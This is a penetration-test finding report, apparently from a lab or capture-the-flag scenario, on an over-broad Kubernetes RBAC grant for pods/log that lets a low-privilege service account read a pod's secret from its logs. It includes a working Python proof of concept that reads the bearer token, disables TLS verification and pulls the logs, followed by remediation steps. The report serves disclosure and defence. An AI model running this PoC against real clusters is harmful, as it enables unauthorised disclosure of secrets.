# Over-Broad RBAC on Kubernetes pods/log Subresource Discloses Secrets via Container Logs (Scenario Flag Captured)

**ID**: over_broad_rbac_on_kubernetes_pods_log_subresource
**Finding status**: SUSPECTED
**Severity**: MEDIUM (CVSS: 6.5)
**Vector**: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
**Target**: https://127.0.0.1:32969 (kube-apiserver for scenario prv-39, published on 127.0.0.1:10501)
**Date**: 2026-11-14 13:43:06
**Endpoint**: /api/v1/namespaces/default/pods/vulnerable-app-5bd9948dc9-b6cqd/log
**Method**: GET
**Flag**: `flag{<redacted>}`

## Overview
The cluster's RBAC policy grants the scenario-scoped identity system:serviceaccount:default:agent-entry read access to the pods/log subresource and list access on pods in namespace default, exceeding the narrow, story-scoped privileges the identity is meant to hold. Container stdout is a read-exposed side channel, so an attacker holding only this low-privilege ServiceAccount token reads application logs of workloads they do not own. The vulnerable-app-5bd9948dc9-b6cqd pod writes the scenario secret to stdout, so the token yields direct secret disclosure.

Differential proof on one API path, with only the credential changed:
- Anonymous (control): HTTP 403 — `pods "vulnerable-app-5bd9948dc9-b6cqd" is forbidden: User "system:anonymous" cannot get resource "pods/log" in API group "" in the namespace "default"`. Zero flag matches in the body.
- Scenario ServiceAccount bearer token (experiment): HTTP 200, body contains `flag{<redacted>}`, one flag match.
- Additional over-grant: `GET /api/v1/namespaces/default/pods?limit=5` with the same token returns HTTP 200, so the identity enumerates every pod in the namespace through the "pods" resource and "list" verb.

The behavior reproduced across two independent runs with identical status codes and identical secret value.

## Severity and CVSS
- **Base Score**: 6.5 (MEDIUM)
- **Vector**: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`

## Classification
- **CWE**: CWE-863 (Incorrect Authorization), CWE-532 (Insertion of Sensitive Information into Log File)
- **OWASP**: A01:2021-Broken Access Control

## Technical Details
Root cause is a Role/RoleBinding granting get on pods/log and list on pods to system:serviceaccount:default:agent-entry in namespace default without resourceNames narrowing. RBAC supports resourceNames scoping for the pods/log subresource, so the grant is limitable to the single workload the identity needs; instead it applies namespace-wide. The second contributing factor is application-side: vulnerable-app writes the protected secret to stdout, so a read-only log permission is sufficient to exfiltrate it. The combination yields direct disclosure. Detection is difficult because HTTP 200 on a log read is indistinguishable from normal operational traffic; the only denial signal available is the anonymous 403 baseline.

## Proof of Concept
The PoC runs an A/B test against the identical API path /api/v1/namespaces/default/pods/vulnerable-app-5bd9948dc9-b6cqd/log, changing only the Authorization header. An unauthenticated GET establishes the baseline: the API server rejects it with HTTP 403 and the message `User "system:anonymous" cannot get resource "pods/log"`. The same GET repeated with the scenario ServiceAccount bearer token from the authorized assumed-breach kubeconfig returns HTTP 200 plus the container stdout containing flag{<redacted>}. Because the only difference between the two requests is the credential, the secret disclosure is causally attributable to the over-broad RBAC grant on the pods/log subresource. A second request with the same token lists namespace pods with HTTP 200, confirming the wider pods/list grant. kubectl was absent from the sandbox, so the identical requests were issued with Python urllib against the kubeconfig server endpoint, returning the same content kubectl logs returns.

```
#!/usr/bin/env python3
# vuln_type : Kubernetes RBAC over-grant on pods/log (secret disclosure via container stdout)
# target    : kube-apiserver of scenario prv-39 (published 127.0.0.1:10501)
# endpoint  : GET /api/v1/namespaces/default/pods/vulnerable-app-5bd9948dc9-b6cqd/log
# expected  : anon -> 403 ; scenario SA token -> 200 + flag{<redacted>}
# prereq    : tools/kc.env holding KAPI=<server> and KTOKEN=<redacted> token>
#             derived from the authorized assumed-breach kubeconfig
# run       : python3 tools/poc_k8s_podlog_flag.py
import re, ssl, urllib.request, urllib.error, sys

env   = open('tools/kc.env').read()
KAPI  = re.search(r'KAPI=(\S+)', env).group(1)
KTOK  = re.search(r'KTOKEN=<redacted>', env).group(1)
PATH_ = "/api/v1/namespaces/default/pods/vulnerable-app-5bd9948dc9-b6cqd/log"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def get(path, headers):
    req = urllib.request.Request(KAPI + path, headers=headers)
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=15) as r:
            return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')

# --- CONTROL: no credential ---
s1, b1 = get(PATH_, {})
print("CONTROL    (anon)     HTTP=%s flag_hits=%d" % (s1, len(re.findall(r'flag\{', b1))))
print("           ", b1.strip()[:180].replace('\n', ' '))

# --- EXPERIMENT: scenario ServiceAccount bearer token ---
s2, b2 = get(PATH_, {"Authorization": "Bearer " + KTOK})
flags = sorted(set(re.findall(r'flag\{[^}]*\}', b2)))
print("EXPERIMENT (SA token) HTTP=%s flag_hits=%d" % (s2, len(re.findall(r'flag\{', b2))))
print("            flags:", flags)

# --- wider grant: namespace pod inventory with the same token ---
s3, _ = get("/api/v1/namespaces/default/pods?limit=5", {"Authorization": "Bearer " + KTOK})
print("POD LIST   (SA token) HTTP=%s" % s3)

if s1 == 403 and s2 == 200 and flags:
    print("PASS: RBAC allows pods/log read -> secret disclosed: %s" % flags[0])
    sys.exit(0)
print("FAIL: differential not reproduced")
sys.exit(1)

```

## Verification
- **Status**: EVIDENCE-GROUNDED
- **Note**: No automated runtime replay applies to this class; finding is grounded in the recorded session evidence and PoC above.

## Impact
A holder of the scenario assumed-breach ServiceAccount token reads stdout of arbitrary pods in namespace default, exposing secrets, API keys, connection strings and tokens that applications print, and enumerates the namespace workload inventory for lateral movement. In this scenario the log stream of vulnerable-app leaked the protected secret flag{<redacted>}, an unauthorized confidentiality breach achieved without exec, secret read, or node access. Kill chain: kubeconfig acquisition -> bearer token -> pods/log get -> plaintext secret.

## Remediation
1. Scope the RBAC grant: replace the namespace-wide rule with a resourceNames-restricted rule, e.g. resources ["pods/log"], resourceNames ["<the-one-pod-the-agent-needs>"], verbs ["get"]. Remove the list verb on pods unless the story requires it.
2. Audit the identity with `kubectl auth can-i --list --as=system:serviceaccount:default:agent-entry -n default` and strip every permission the scenario does not require.
3. Stop writing secrets to stdout: read credentials from mounted Secrets or environment at runtime and never print them; gate diagnostic output behind a log level that is disabled in production and redact known secret patterns.
4. Enable Kubernetes audit logging with a RequestResponse-level rule for the pods/log subresource and alert on non-human ServiceAccount reads.
5. Rotate the exposed secret and the ServiceAccount token, and shorten the bound-token lifetime.
